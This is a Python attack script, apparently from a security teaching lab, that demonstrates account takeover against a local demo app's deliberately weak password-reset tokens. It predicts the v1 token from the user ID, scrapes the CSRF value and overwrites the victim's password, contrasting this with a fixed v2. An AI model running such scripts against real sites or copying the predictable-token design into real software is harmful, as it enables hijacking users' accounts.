#!/usr/bin/env python3
"""
ATAC 4.6 - Token de reset parola predictibil/reutilizabil
==========================================================

In v1 token-ul este (user.id * 1234) % 10000 -> cu maxim 10000
incercari il ghicim. In demo facem direct calculul, deoarece
algoritmul este (intentionat) trivial.

In v2 token-ul are 256 de biti random + expirare 15 min + single-use.

Folosire:
    python3 attacks/06_password_reset.py [target_user_id]
"""
import requests
import re
import sys

BASE = 'http://localhost:8000'


def predict_v1_token(user_id):
    return f'{(user_id * 1234) % 10000:04d}'


def get_csrf(session, url):
    r = session.get(url)
    m = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', r.text)
    return m.group(1) if m else None


def main():
    target_id = int(sys.argv[1]) if len(sys.argv) > 1 else 4   # 'victim' if seed in order
    token = predict_v1_token(target_id)
    print('=' * 60)
    print(f'  ATTACK 4.6 - Password reset token attack on user_id={target_id}')
    print('=' * 60)
    print(f'  Predicted token (v1 algo): {token}')

    reset_url = f'{BASE}/accounts/reset-password/{token}/'
    s = requests.Session()
    r = s.get(reset_url, allow_redirects=False)
    if r.status_code != 200:
        print(f'  [-] reset URL returned {r.status_code} - token rejected')
        if r.status_code == 302:
            print('      probably redirected to forgot_password page (token invalid)')
        print('  >>> Either v2 (fixed) is active, or no token exists for this user yet.')
        print('      Hint: trigger a reset request first via /accounts/forgot-password/')
        sys.exit(0)

    csrf = get_csrf(s, reset_url)
    new_pw = 'PWNED_BY_ATTACKER_42!'
    r = s.post(reset_url, data={
        'csrfmiddlewaretoken': csrf,
        'password': new_pw,
    }, headers={'Referer': reset_url}, allow_redirects=False)

    if r.status_code in (302, 301):
        print(f'  [+] PASSWORD RESET SUCCESS')
        print(f'      The target account password is now: {new_pw}')
        print('  >>> VULNERABILITY CONFIRMED: account taken over via predictable token.')
    else:
        print(f'  [-] reset POST returned {r.status_code}')
        print('  >>> SECURE: token rejected.')


if __name__ == '__main__':
    main()
